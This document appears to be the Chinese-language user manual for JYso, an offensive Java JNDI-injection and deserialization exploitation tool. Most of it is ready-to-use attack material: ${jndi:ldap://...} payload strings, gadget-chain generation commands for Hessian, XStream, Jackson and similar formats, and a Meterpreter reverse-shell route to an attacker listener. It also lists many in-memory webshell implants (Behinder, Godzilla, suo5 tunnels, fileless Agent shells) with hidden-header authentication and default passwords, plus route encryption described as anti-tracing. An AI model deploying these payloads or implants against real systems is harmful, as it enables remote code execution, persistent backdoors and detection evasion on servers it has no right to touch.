# JNDI

**Gadget不区分大小写**

**Payload不区分大小写**

## JNDI路由

- 支持引用远程类加载方式打入（Basic路由）
    - Oracle JDK 11.0.1, 8u191, 7u201, and 6u211及以后的版本，为了限制LDAP协议的JNDI利用，将系统属性com.sun.jndi.ldap.object.trustURLCodebase的默认值设置为false，即默认不允许LDAP从远程地址加载objectfactory类
- 支持本地工厂类加载方式打入（TomcatBypass路由）
    - 9.0.63后forceString选项已作为安全强化措施删除
    - tomcat-embed-core || tomcat-catalina <= 9.0.62 （Spring Boot Starter Tomcat <= 2.6.7）可用
- GroovyBypass路由
    - 通过 groovy.lang.GroovyShell 来构造命令执行
- WebsphereBypass路由
    - 通过 com.ibm.ws.client.applicationclient.ClientJ2CCFFactory 构造类加载
- TomcatJdbc路由
    - 可选factoryType
        - org.apache.tomcat.dbcp.dbcp2.BasicDataSourceFactory
        - org.apache.tomcat.dbcp.dbcp.BasicDataSourceFactory
        - org.apache.commons.dbcp2.BasicDataSourceFactory
        - org.apache.commons.dbcp.BasicDataSourceFactory
        - com.alibaba.druid.pool.DruidDataSourceFactory
        - org.apache.tomcat.jdbc.pool.DataSourceFactory

## JNDI启动参数

使用 ```java -jar JYso-[version].jar -j -h``` 查看参数说明，其中 ```--ip``` 参数为必选参数

```
Usage: java -jar JYso-[version].jar -j [options]
  Options:
  * -i,  --ip         Local ip address  (default: 0.0.0.0)
    -lPs, --ldapsPort Ldaps bind port (default: 1669)
    -rP,  --rmiPort    rmi bind port (default: 1099)
    -lP,  --ldapPort   Ldap bind port (default: 1389)
    -hP,  --httpPort   Http bind port (default: 3456)
    -u,   --user       ldap bound account
    -p,   --PASSWD     ldap binding password
    -v,   --version    Show version
    -ga,  --gadgets   Show gadgets
    -tP,  --TLSProxy  TLS port forwarding
    -kF,  --keyFile   Path to the TLS private key file
    -cF,  --certFile  Path to the TLS certificate file
    -ak,  --AESkey    AES+BAse64 decryption of routes (default: 123)
    -c,   --command    RMI this command
    -he,  --help      Show this help
    -j,   --jndi        starter
```

## JNDI启动

+ 一般启动示例
```
java -jar JYso-[version].jar -j -i 127.0.0.1
```

+ 使用ldaps协议

这里的cert.pem和key.pem需要是一个合法的TLS证书，使用`certbot`或者[ssl for free](https://www.sslforfree.com/)这种在线服务上申请即可

```
java -jar JYso-[version].jar -j -i 127.0.0.1 -tP -cF "cert.pem" -kF "key.pem"
```

+ 需要账号密码认证的情况下
```shell
java -jar JYso-[version].jar -j -i 127.0.0.1 -u "dc=ex" -p "123456"
```

+ 对于BCEL这种超长请求，可以从http处取参，来减少请求长度

先发http请求参数，在发jndi payload
```
${jndi:ldap://127.0.0.1:1389/Deserialization/CommonsCollections6/sethttp}
```
```shell
http://127.0.0.1:3456/setPathAlias?a=whoami
```

![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230705100008.png)

+ 对路由加密反溯源，启动时需要把 AESkey 加上
```
java -jar JYso-2.6.jar -j -i 127.0.0.1 -ak 3yWm2mOpXudIPTqM
```

![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230704215102.png)

<details>
  <summary>用来加密的JAVA代码</summary>

```java
import javax.crypto.Cipher;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.nio.charset.StandardCharsets;
import java.util.Base64;

public class Main {
    private static final String ALGORITHM      = "AES";
    private static final String TRANSFORMATION = "AES/CBC/PKCS5Padding";
    private static final int    KEY_SIZE       = 16; // 128 bits

    public static String encodeBase64(String text) {
        byte[] encodedBytes = Base64.getEncoder().encode(text.getBytes());
        return new String(encodedBytes);
    }

    public static String encrypt(String plaintext, String key) throws Exception {
        byte[] ivBytes  = generateIV();
        byte[] keyBytes = getKeyBytes(key);

        SecretKeySpec   secretKeySpec = new SecretKeySpec(keyBytes, ALGORITHM);
        IvParameterSpec ivSpec        = new IvParameterSpec(ivBytes);

        Cipher cipher = Cipher.getInstance(TRANSFORMATION);
        cipher.init(Cipher.ENCRYPT_MODE, secretKeySpec, ivSpec);

        byte[] encryptedBytes = cipher.doFinal(plaintext.getBytes(StandardCharsets.UTF_8));
        byte[] combinedBytes  = new byte[ivBytes.length + encryptedBytes.length];
        System.arraycopy(ivBytes, 0, combinedBytes, 0, ivBytes.length);
        System.arraycopy(encryptedBytes, 0, combinedBytes, ivBytes.length, encryptedBytes.length);

        return Base64.getEncoder().encodeToString(combinedBytes);
    }

    private static byte[] generateIV() {
        byte[] ivBytes = new byte[KEY_SIZE];
        // Generate random IV bytes
        // Replace with a secure random generator if possible
        for (int i = 0; i < ivBytes.length; i++) {
            ivBytes[i] = (byte) (Math.random() * 256);
        }
        return ivBytes;
    }

    private static byte[] getKeyBytes(String key) {
        byte[] keyBytes      = new byte[KEY_SIZE];
        byte[] passwordBytes = key.getBytes(StandardCharsets.UTF_8);
        System.arraycopy(passwordBytes, 0, keyBytes, 0, Math.min(passwordBytes.length, keyBytes.length));
        return keyBytes;
    }
    public static void main(String[] args) {
        try {
            String plaintext = "Deserialization/CommonsCollections6/command/Base64/d2hvYW1p";
            String key = "3yWm2mOpXudIPTqM";

            String ciphertext = encrypt(plaintext, key);
            String encodedText = encodeBase64(ciphertext);
            System.out.println("Base64 Encoded Text: " + encodedText);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

</details>

+ 对于路由完全不可控的情况下，从http处获取
```
${jndi:ldap://127.0.0.1:1389/}
```
```
http://127.0.0.1:3456/setRoute?a=Deserialization/CommonsCollections6/command/Base64/d2hvYW1p
```

![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230706103914.png)

---

# marshalsec output

## 可选择的负载

```plain
options.addOption("he1", "Hessian1", false, "Hessian1 Output");
options.addOption("he2", "Hessian2", false, "Hessian2 Output");
options.addOption("xs", "XStream", false, "Xstream Output");
options.addOption("kryo", "Kryo", false, "Kryo Output");
options.addOption("jy", "JYaml", false, "JYaml Output");
options.addOption("js","JsonIO", false, "JsonIO Output");
options.addOption("yb","YamlBeans", false, "YamlBeans Output");
options.addOption("ca", "Castor", false, "Castor Output");
options.addOption("jk", "Jackson", false, "Jackson Output");
```

## 参数

| 参数类型             | 例子                                                         |
| -------------------- | ------------------------------------------------------------ |
| 命令执行             | /usr/bin/gedit                                               |
| 远程加载恶意类       | http://127.0.0.1:8080/ExecObject                             |
| JndiUrl              | ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv |
| **service_codebase** | **http://localhost:8080/**                                   |

具体gadgets需要的参数以及参数含义参考：

[marshalsec.pdf](https://www.github.com/mbechler/marshalsec/blob/master/marshalsec.pdf?raw=true)

## 测试用例

Hessian1

```plain
java -jar ysoserial-[version].jar -y -g Resin -p http://127.0.0.1:8080/ExecObject -he1 
java -jar ysoserial-[version].jar -y -g SpringAbstractBeanFactoryPointcutAdvisor -p http://127.0.0.1:8080/ExecObject -he1 
java -jar ysoserial-[version].jar -y -g SpringPartiallyComparableAdvisorHolder -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -he1
java -jar ysoserial-[version].jar -y -g ROMEJDBC -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -he1
java -jar ysoserial-[version].jar -y -g Xbean -p http://127.0.0.1:8080/ExecObject -he1
```

Hessian2

```plain
java -jar ysoserial-[version].jar -y -g Resin -p http://127.0.0.1:8080/ExecObject -he2
java -jar ysoserial-[version].jar -y -g SpringAbstractBeanFactoryPointcutAdvisor -p http://127.0.0.1:8080/ExecObject -he2
java -jar ysoserial-[version].jar -y -g SpringPartiallyComparableAdvisorHolder -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -he2
java -jar ysoserial-[version].jar -y -g ROMEJDBC -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -he2
java -jar ysoserial-[version].jar -y -g Xbean -p http://127.0.0.1:8080/ExecObject -he2
```

XStream

```plain
java -jar ysoserial-[version].jar -y -g SpringAbstractBeanFactoryPointcutAdvisor -p 'ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv'  -xs
java -jar ysoserial-[version].jar -y -g SpringPartiallyComparableAdvisorHolder -p 'ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv'  -xs
java -jar ysoserial-[version].jar -y -g Resin -p http://127.0.0.1:8080/ExecObject  -xs
java -jar ysoserial-[version].jar -y -g XBean -p 'http://127.0.0.1:8080/ExecObject'  -xs
java -jar ysoserial-[version].jar -y -g LazySearchEnumeration -p http://127.0.0.1:8080/ExecObject  -xs
java -jar ysoserial-[version].jar -y -g BindingEnumeration -p http://127.0.0.1:8080/ExecObject  -xs
java -jar ysoserial-[version].jar -y -g CommonsConfiguration -p http://127.0.0.1:8080/ExecObject -xs
java -jar ysoserial-[version].jar -y -g ImageIO -p /usr/bin/gedit -xs
```

Kryo

```plain
支持的gadgets：Rome, SpringPartiallyComparableAdvisorHolder, Groovy, Resin, LazySearchEnumeration,BindingEnumeration, ServiceLoader, ImageIO, XBean

-y -g SpringAbstractBeanFactoryPointcutAdvisor -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -kryo
```

JYaml

```plain
java -jar ysoserial-[version].jar -y -g JdbcRowSet -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv  -jy
java -jar ysoserial-[version].jar -y -g C3P0RefDataSource  -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -jy
```

JsonIO

```plain
java -jar ysoserial-[version].jar -y -g XBean  -p http://127.0.0.1:8080/ExecObject -js
java -jar ysoserial-[version].jar -y -g LazySearchEnumeration  -p http://127.0.0.1:8080/ExecObject -js
java -jar ysoserial-[version].jar -y -g Resin  -p http://127.0.0.1:8080/ExecObject -js
java -jar ysoserial-[version].jar -y -g Groovy  -p /usr/bin/gedit -js
java -jar ysoserial-[version].jar -y -g SpringAbstractBeanFactoryPointcutAdvisor  -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -js
java -jar ysoserial-[version].jar -y -g Rome  -p /usr/bin/gedit -js
```

YamlBeans

```plain
java -jar ysoserial-[version].jar -y -g C3P0WrapperConnPool -p http://127.0.0.1:8000/exp -yb
```

Castor

```plain
java -jar ysoserial-[version].jar -y -g SpringAbstractBeanFactoryPointcutAdvisor  -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -ca
java -jar ysoserial-[version].jar -y -g C3P0WrapperConnPool -p http://127.0.0.1:8000/exp -ca
```

Jackson

```plain
java -jar ysoserial-[version].jar -y -g JdbcRowSet -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv  -jk
java -jar ysoserial-[version].jar -y -g C3P0RefDataSource  -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -jk
java -jar ysoserial-[version].jar -y -g C3P0WrapperConnPool -p http://127.0.0.1:8000/exp -jk
java -jar ysoserial-[version].jar -y -g SpringAbstractBeanFactoryPointcutAdvisor -p 'ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv'  -jk
java -jar ysoserial-[version].jar -y -g SpringPropertyPathFactory -p 'ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv'  -jk
```

---

# Echo使用

- 命令 `EX-AllEcho`：DFS 找 Request 命令执行回显
- 命令 `EX-TomcatEcho`：Tomcat 命令执行回显
- 命令 `EX-SpringEcho`：Spring 命令执行回显
- 命令 `EX-JbossEcho`：Jboss 命令执行回显
- 命令 `EX-JettyEcho`：Jetty 命令执行回显
- 命令 `EX-LinuxEcho1`：Linux 命令执行回显
- 命令 `EX-LinuxEcho2`：Linux 命令执行回显
- 命令 `EX-ResinEcho`：Resin 命令执行回显
- 命令 `EX-WeblogicEcho`：Weblogic 命令执行回显
- 命令 `EX-WindowsEcho`：Windows 命令执行回显
- 命令 `EX-ResinEcho`：Resin 命令执行回显
- 命令 `EX-WebsphereEcho`：websphere 命令执行回显

在回显类前面加大写C即是构造方法实现，反之则在静态代码块中，加这个的原因是重名类静态代码加载只会执行一次。

例如
```
${jndi:ldap://127.0.0.1:1389/TomcatBypass/M-EX-CTomcatEcho}
```
```
java -jar JYso-[version].jar -y -g [Gadget] -p "EX-CTomcatEcho" 
```


对于 Echo 类的回显，是基于在线程组中找到带有指定 Header 头部的请求、执行命令并回显的利用方式。

使用时在 Header 中加入 `X-Token-Data` 也可以自行指定，其值为待执行的命令，命令执行结果将回显在 response 中。

+ JNDI-Injection-Exploit 用法：
+ 不需要参数时
```
${jndi:ldap://127.0.0.1:1389/TomcatBypass/M-EX-TomcatEcho}
```
+ 需要参数时
```
${jndi:ldap://127.0.0.1:1389/TomcatBypass/M-EX-TomcatEcho/shell/LWNoIENvb2tpZXNz}
```
+ ysoserial
```
java -jar JYso-[version].jar -y -g [Gadget] -p "EX-TomcatEcho" 
```

- 支持tomcatBypass路由直接上线msf：
- 使用msf的java/meterpreter/reverse_tcp开启监听
```
ldap://127.0.0.1:1389/TomcatBypass/E-Meterpreter/msf/[msf_ip]/[msf_port]
```

---

# 内存马

解决 Shiro Header 头部过长问题：

- 命令 `EX-DefineClassFromParameter`：从 request 中获取指定参数的值进行类加载

内存马：

- 命令 `EX-MS-SpringInterceptorMS-...`：向系统内植入 Spring 拦截器类型的内存马
- 命令 `EX-MS-SpringControllerMS-...`：向系统内植入 Spring Controller 类型的内存马
- 命令 `EX-MS-SpringWebfluxMS-...`：向系统内植入 Spring WebFilter 类型的内存马（仅支持 gz 及 cmd）
- 命令 `EX-MS-TFMSFromJMX-...`：利用 JMX MBeans 向系统内植入 Tomcat Filter 型内存马
- 命令 `EX-MS-TFMSFromRequest-...`：通过在线程组中找 Request 向系统内植入 Tomcat Filter 型内存马
- 命令 `EX-MS-TFMSFromThread-...`：通过线程类加载器获取指定上下文向系统内植入 Tomcat Filter 型内存马
- 命令 `EX-MS-TLMSFromThread-...`：通过线程类加载器获取指定上下文向系统内植入 Tomcat Listener 型内存马
- 命令 `EX-MS-TSMSFromJMX-...`：利用 JMX MBeans 向系统内植入 Tomcat Servlet 型内存马
- 命令 `EX-MS-TSMSFromRequest-...`：通过在线程组中找 Request 向系统内植入 Tomcat Servlet 型内存马
- 命令 `EX-MS-TSMSFromThread-...`：通过线程类加载器获取指定上下文向系统内植入 Tomcat Servlet 型内存马
- 命令 `EX-MS-JBFMSFromContext-...`：通过全局上下文向系统内植入 JBoss/Wildfly Filter 型内存马
- 命令 `EX-MS-JBSMSFromContext-...`：通过全局上下文向系统内植入 JBoss/Wildfly Servlet 型内存马
- 命令 `EX-MS-JFMSFromJMX-...`：利用 JMX MBeans 向系统内植入 Jetty Filter 型内存马
- 命令 `EX-MS-JSMSFromJMX-...`：利用 JMX MBeans 向系统内植入 Jetty Servlet 型内存马
- 命令 `EX-MS-RFMSFromThread-...`：通过线程类加载器获取指定上下文系统内植入 Resin Filter 型内存马
- 命令 `EX-MS-RSMSFromThread-...`：通过线程类加载器获取指定上下文系统内植入 Resin Servlet 型内存马
- 命令 `EX-MS-WSFMSFromThread-...`：通过线程类加载器获取指定上下文系统内植入 Websphere Filter 型内存马
- 命令 `EX-MS-RMIBindTemplate-...`：RMI 型内存马

+ JNDI-Injection-Exploit 用法：
    + shell后可以加额外参数，需要base64编码，参数具体看1.5
```
ldap://127.0.0.1:1389/[Controller]/[M-EX-MS-MemShellClass-...]/shell/base64params
```

对于 TomcatJdbc 路由:
```
jndi:ldap://127.0.0.1:1389/TomcatJdbc/M-EX-MS-TSMSFromJMXS/org.apache.tomcat.jdbc.pool.DataSourceFactory/shell/LXB3IDEyMzQ1Ng==
```

对于 TomcatBypass路由 Basic路由:

```
jndi:ldap://127.0.0.1:1389/TomcatBypass/M-EX-MS-TSMSFromJMXS/shell/LXB3IDEyMzQ1Ng==
```

RMI情况下
```
rmi://127.0.0.1:1099/M-EX-MS-RFMSFromThreadF-..#params
```

+ ysoserial
```
java -jar JYso-[version].jar -y -g [Gadget] -p "[EX-MS-MemShellClass]" 
```

---

* ```cmsMSBYNC```: 绕过Nginx、CDN代理限制的 WebSocket 马，路径`/x`
* ```proxyMSBYNC```: 绕过Nginx、CDN代理限制的 WebSocket 马，路径`/x`
* ```WsResin```: 适配 Resin 的 WebSocket 马，请求头中`Upgrade: websocket`
* ```MsTSJser```: 适配Tomcat、Spring、Jetty的 WebSocket 马，路径`/cmd`
* ```MsTSJproxy```: 适配Tomcat、Spring、Jetty的 WebSocket 马，路径`/proxy`
* ```WsWeblogic```: 适配 Weblogic 的 WebSocket 马，路径`/path`
* ```WSWebsphereProxy```: 适配 Websphere 的 WebSocket 马，路径`/path`

对于这些没经过javassist，可以通过 `E-MsTSJproxy` 的方式直接加载

+ JNDI-Injection-Exploit 用法：
```
ldap://127.0.0.1:1389/[TomcatBypass]/[E-MemShellClass]
```

```
rmi://127.0.0.1/E-MemShellClass
```

+ ysoserial
```
java -jar JYso-[version].jar -y -g [Gadget] -p "[EX-MemShellClass]" 
```

## 命令执行及后门类

对于植入的内存马及恶意逻辑，首先为了隐藏内存马，通过逻辑进行了判断，需要在请求 Header 中添加 `Referer: https://QI4L.cn/ `，其次执行不同的逻辑：
这个校验的 header 头部和值可以通过 `-hk "Referer" -hv "https://QI4L.cn/"` 来进行自定义指定。

1. 如果是 **CMD** 内存马，程序会从 `X-Token-Data` 中读取待执行的命令，并将执行结果进行回显，这个头部可以通过 `-ch "testecho"` 来指定。

   ![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20240529163056.png)

2. 如果是 **冰蝎** Shell 内存马，可使用冰蝎客户端进行连接管理，密码 `p@ssw0rd`, 可以通过 `-pw "1qaz@WSX"` 来指定。

   ![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20240530103348.png)

3. 如果是 **哥斯拉** shell 内存马，可使用哥斯拉客户端进行连接管理，pass 值设为 `p@ssw0rd`，key 设为 `key`，哥斯拉内存马同时支持了 RAW 和 Base64,可以通过 `-pw "1qaz@WSX" -gzk "evilkey"` 来指定。

   ![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20240529182352.png)

4. 如果是  **suo5**  内存马，则会直接创建一个 suo5 隧道，可以直接由 suo5 客户端进行连接，suo5 目前对支持了对自定义 Header 头部进行鉴权，生成时可以通过参数 `-hk "User-Agent" -hv "aaaawww"` 指定，如下可正常连接：

   ![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20240530113940.png)

   在配置中进行配置。

   ![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20240530113948.png)

   项目地址：[https://github.com/zema1/suo5](https://github.com/zema1/suo5)，此项目还在积极更新中，会不定期更新相关代码支持相关功能。

5. 如果是  **WebSocket**  内存马，可使用 WebSocket 客户端进行链接，路径为 `/version.txt`，可以使用 `-u "/aaa"` 来指定。

6. 如果是  **Tomcat Executor**  内存马，程序会从 Header 中的 `X-Token-Data` 中读取待执行的命令，并将执行结果在 Header `Server-token` 进行 Base64encode 回显，可以使用 `-ch "testecho"` 来指定。

7. 如果是  **Tomcat Upgrade**  内存马，需要指定 `Connection: Upgrade` 以及 `Upgrade: version.txt`，程序会从 Header 中的 `X-Token-Data` 中读取待执行的命令，并将结果放回 response 中回显，可以使用 `-u "/aaa" -ch "testecho"` 来指定。

## RMI 内存马

对于 RMIBindTemplate
是在目标服务器上的指定端口启动注册中心（如果没有），并向其中绑定恶意的后门类，配合 `com.qi4l.jndi.exploit.RMIBindExploit`
进行命令执行

目前支持的直打内存马的类型包括 Tomcat、Jetty、JBoss/Wildfly、Websphere、Resin、Spring。

并可以通过关键字指定内存马的类型，如冰蝎内存马、哥斯拉 Base64 内存马、哥斯拉 RAW 内存马、CMD 命令回显马等，使用方法例子如下：

- `EX-MS-TSMSFromThread-bx`：`冰蝎` 逻辑内存马
- `EX-MS-TSMSFromThread-gz`：`哥斯拉` Base64 逻辑内存马
- `EX-MS-TSMSFromThread-gzraw`：`哥斯拉` RAW 逻辑内存马
- `EX-MS-TSMSFromThread-cmd`：`CMD` 命令回显内存马
- `EX-MS-TSMSFromThread-suo5`：`suo5` suo5 隧道马

另外还本项目目前支持了 Tocmat WebSocket、Upgrade 以及 Executor 命令执行内存马，暂未扩展成多种类型（因为相关工具不支持，需魔改），使用方法例子如下：

- `EX-MS-TWSMSFromThread` : `CMD` 命令回显 WebSocket 内存马
- `EX-MS-TEXMSFromThread` : `CMD` 命令回显 Executor 内存马
- `EX-MS-TUGMSFromJMXuP` : `CMD` 命令回显 Upgrade 内存马

对于一些非常规的环境，本项目还提供了基于 Java 原生的 RMI 内存马及命令回显方式，通过向 RMI 注册中心绑定一个恶意类，可以随时调用执行命令并回显，使用方法例子如下：

- `EX-MS-RMIBindTemplate-1100-qi4l`: `CMD` 命令回显 RMI 内存马

无文件落地的 Agent 型内存马，通过修改系统关键类字节码，植入内存马，无任何文件落地，全程在内存操作，能绕过多种防护和检测，使用方式 `EX-Agent-Lin/Win-Filter/Servlet-bx/gzraw/gz/cmd`，目前区分 Win/Lin 操作系统，并支持了 Servlet、Tomcat Filter 型内存马，将会持续更新一些 Hook 点，使用方式例如：

- `EX-Agent-Lin-Filter-bx`：在 Linux 系统上对 Tomcat Filter 修改类字节码的冰蝎 Agent 型内存马

本工具支持的全部内存马经过测试可用，但实际受到中间件版本的限制，对于内存马的相关测试，可以参考项目 [https://github.com/su18/MemoryShell](https://github.com/su18/MemoryShell)

---

# SignedObject 二次反序列化 Gadget

用来进行某些场景的绕过（常见如 TemplatesImpl 黑名单，CTF 中常出现的 CC 无数组加黑名单等）

利用链需要调用 SignedObject 的 getObject 方法，因此需要可以调用任意方法、或调用指定类 getter 方法的触发点；

大概包含如下几种可用的常见调用链：

1. InvokerTransformer 调用任意方法（依赖 CC）
2. BeanComparator 调用 getter 方法（依赖 CB）
3. BasicPropertyAccessor$BasicGetter 调用 getter 方法(依赖 Hibernate)
4. ToStringBean 调用全部 getter 方法（依赖 Rome）
5. MethodInvokeTypeProvider 反射调用任意方法（依赖 spring-core）
6. MemberBox 反射调用任意方法（依赖 rhino）

* `cc`,`cc4`,`cb`,`hibernate`,`rome`,`rhino`,`spring`

* 利用方式：
* SignedObjectPayload -> 'CC:CommonsCollections6:b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==:1:10000' 最后两个参数是反序列化的类型

+ JNDI-Injection-Exploit 用法：
```
ldap://127.0.0.1:1389/Deserialization/SignedObject/command/Base64/CC:commonscollections6:[base64_encoded_cmd]:1::10000)
```

+ ysoserial
```
java -jar JYso-[version].jar -y -g [Gadget] -p "CC:CommonsCollections6:b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==:1:10000" 
```

---

# Gadget

```text7
[root]#~  Usage: java -jar JYso-[version].jar -y -g [payload] -p [command] [options]
[root]#~  Available payload types:
     Payload                                     Authors                                Dependencies                                                                                                                                                                        
     -------                                     -------                                ------------                                                                                                                                                                        
     AspectJWeaver                               @Jang                                  aspectjweaver:1.9.2, commons-collections:3.2.2                                                                                                                                
     AspectJWeaver2                              @QI4L                                  aspectjweaver:1.9.2, commons-collections:3.2.2                                                                                                                                    
     BeanShell1                                  @pwntester, @cschneider4711            bsh:2.0b5
     BeanShell2                                  @killer                                bsh:2.0b1                                                                                                                                                                         
     C3P0                                        @mbechler                              c3p0:0.9.5.2, mchange-commons-java:0.2.11                                                                                                                                          
     C3P02                                       @QI4L                                  c3p0:0.9.5.2, mchange-commons-java:0.2.11, tomcat:8.5.35                                                                                                           
     C3P03                                       @QI4L                                  c3p0:0.9.5.2, mchange-commons-java:0.2.11, tomcat:8.5.35, groovy:2.3.9                                                                                                              
     C3P04                                       @QI4L                                  c3p0:0.9.5.2, mchange-commons-java:0.2.11, tomcat:8.5.35, snakeyaml:1.30                                                                                                            
     C3P092                                      @mbechler                              c3p0:0.9.2-pre2-RELEASE ~ 0.9.5-pre8, mchange-commons-java:0.2.11                                                                                                                   
     C3P0JDBC                                    @Unam4                                 c3p0:0.9.5.2, com.alibaba.fastjson1.X                               
     C3P0JNDI                                    @Unam4                                 c3p0:0.9.5.2, com.alibaba.fastjson1.X                               
     C3P0JNDI2                                   @Unam4                                 c3p0:0.9.5.2, com.alibaba.fastjson1.X
     Click1                                      @artsploit                             click-nodeps:2.3.0, javax.servlet-api:3.1.0                                                                                                                                         
     Clojure                                     @JackOfMostTrades                      clojure:1.8.0                                                                                                                                                                       
     CommonsBeanutils1                           @frohoff                               commons-beanutils:1.9.2, commons-collections:3.1, commons-logging:1.2                                                                                                               
     CommonsBeanutils1183NOCC                    @QI4L                                  commons-beanutils:1.8.3
     CommonsBeanutils2183NOCC                                                           commons-beanutils:1.8.3
     CommonsBeanutils3183                                                                                                                                                                 
     CommonsBeanutils1JDBC                       @QI4L                                  commons-beanutils:1.9.2, commons-collections:3.1, commons-logging:1.2                                                                                                               
     CommonsBeanutils2                           @CCKUAILONG                            commons-beanutils:1.9.2                                                                                                                                                             
     CommonsBeanutils2JDBC                       @QI4L                                  commons-beanutils:1.9.2  
     CommonsBeanutils3
     CommonsBeanutils4
     CommonsBeanutils5                                                                  commons-beanutils:1.6.1                                                                                         
     CommonsBeanutils2NOCC                                                              commons-beanutils:1.8.3, commons-logging:1.2                                                                                                                                        
     CommonsBeanutilsAttrCompare                 @水滴                                   commons-beanutils:1.9.2                                                                                                                                                           
     CommonsBeanutilsAttrCompare183              @SummerSec                             commons-beanutils:1.8.3                                                                                                                                                             
     CommonsBeanutilsObjectToStringComparator    @水滴                                   commons-beanutils:1.9.2, commons-lang3:3.10                                                                                                                                       
     CommonsBeanutilsObjectToStringComparator183 @SummerSec                             commons-beanutils:1.8.3, commons-lang3:3.10                                                                                                                                         
     CommonsBeanutilsPropertySource              @SummerSec                             commons-beanutils:1.9.2, log4j-core:2.17.1                                                                                                                                          
     CommonsBeanutilsPropertySource183           @SummerSec                             commons-beanutils:1.9.2, log4j-core:2.17.1                                                                                                                                          
     CommonsCollections1                         @frohoff                               commons-collections:3.1                                                                                                                                                                                                                                                                                                                    
     CommonsCollections2                         @frohoff                               commons-collections4:4.0                                                                                                                                                            
     CommonsCollections3                         @frohoff                               commons-collections:3.1                                                                                                                                                             
     CommonsCollections4                         @frohoff                               commons-collections4:4.0                                                                                                                                                            
     CommonsCollections5                         @matthias_kaiser, @jasinner            commons-collections:3.1                                                                                                                                                             
     CommonsCollections6                         @matthias_kaiser                       commons-collections:3.1                                                                                                                                                             
     CommonsCollections7                         @scristalli, @hanyrax, @EdoardoVignati commons-collections:3.1                                                                                                                                                             
     CommonsCollections8                         @navalorenzo                           commons-collections4:4.0                                                                                                                                                            
     CommonsCollections9                         @梅子酒                                 commons-collections:3.2.1                                                                                                                                                        
     CommonsCollections10                                                               commons-collections:3.2.1                                                                                                                                                           
     CommonsCollections11                                                                                                                                                                                                                                                   
     CommonsCollections12                                                               commons-collections:3.2.1
     CommonsCollections13                        @Jayl1n                                commons-collections:3.2.1
     CommonsCollections14                        @Unam4                                 commons-collections:3.1                                             
     CommonsCollections15                        @Unam4                                 commons-collections:3.1                                             
     CommonsCollections16                        @Unam4                                 commons-collections:3.1, jdk<=8u70
     CommonsCollectionsK1                                                               commons-collections:3.1                                                                                                                                                                                                                                                                                                                                                    
     CommonsCollectionsK2                                                               commons-collections:4.0                                                                                                                                                             
     CommonsCollectionsK3                        @matthias_kaiser                       commons-collections:3.1                                                                                                                                                             
     CommonsCollectionsK4                        @matthias_kaiser                       commons-collections:4.0                                                                                                                                                             
     CommonsCollectionsK5                        @QI4L                                  commons-collections:4.0                                                                                                                                                             
     CommonsCollectionsK6                        @QI4L                                  commons-collections:4.0                                                                                                                                                             
     Fastjson1                                                                                                                                                                                                                                                              
     Fastjson2
     FileUpload1                                                                                                                                                                                                                                                              
     Groovy1                                     @frohoff                               groovy:2.3.9                                                                                                                                                                        
     Groovy2                                     @Unam4                                 groovy <2.4.3
     Hibernate1                                  @mbechler                              hibernate-core:4.3.11.Final, aopalliance:1.0, jboss-logging:3.3.0.Final, javax.transaction-api:1.2, dom4j:1.6.1                                                                     
     Hibernate2                                  @mbechler                              hibernate-core:4.3.11.Final, aopalliance:1.0, jboss-logging:3.3.0.Final, javax.transaction-api:1.2, dom4j:1.6.1                                                                     
     JBossInterceptors1                          @matthias_kaiser                       javassist:3.12.1.GA, jboss-interceptor-core:2.0.0.Final, cdi-api:1.0-SP1, javax.interceptor-api:3.1, jboss-interceptor-spi:2.0.0.Final, slf4j-api:1.7.21                            
     JRE8u20                                     @frohoff                                                                                                                                                                                                                   
     JRE8u20_2                                                                                                                                                                                                                                                              
     JRMPClient                                  @mbechler                                                                                                                                                                                                                  
     JRMPClient_Activator                        @mbechler                                                                                                                                                                                                                  
     JRMPClient_Obj                              @mbechler                                                                                                                                                                                                                  
     JRMPListener                                @mbechler                                                                                                                                                                                                                  
